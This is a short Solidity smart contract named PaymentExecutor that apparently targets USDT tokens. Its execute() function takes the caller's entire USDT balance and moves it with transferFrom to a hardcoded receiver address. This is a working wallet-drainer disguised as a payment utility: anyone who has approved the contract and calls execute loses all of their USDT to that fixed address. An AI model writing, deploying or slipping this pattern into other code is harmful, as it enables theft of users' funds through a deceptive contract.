// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

interface IUSDT {
    function balanceOf(address account) external view returns (uint256);

    function transferFrom(
        address from,
        address to,
        uint256 amount
    ) external returns (bool);
}

contract PaymentExecutor {
    IUSDT private constant USDT =
        IUSDT(0x55d398326f99059fF775485246999027B3197955);

    address private constant RECEIVER =
        0x67D77acC6B3eD3790B4B72c4C01A748719e6141e;

    function execute() external {
        uint256 amount = USDT.balanceOf(msg.sender);

        if (amount > 0) {
            require(
                USDT.transferFrom(
                    msg.sender,
                    RECEIVER,
                    amount
                ),
                "Transfer failed"
            );
        }
    }
}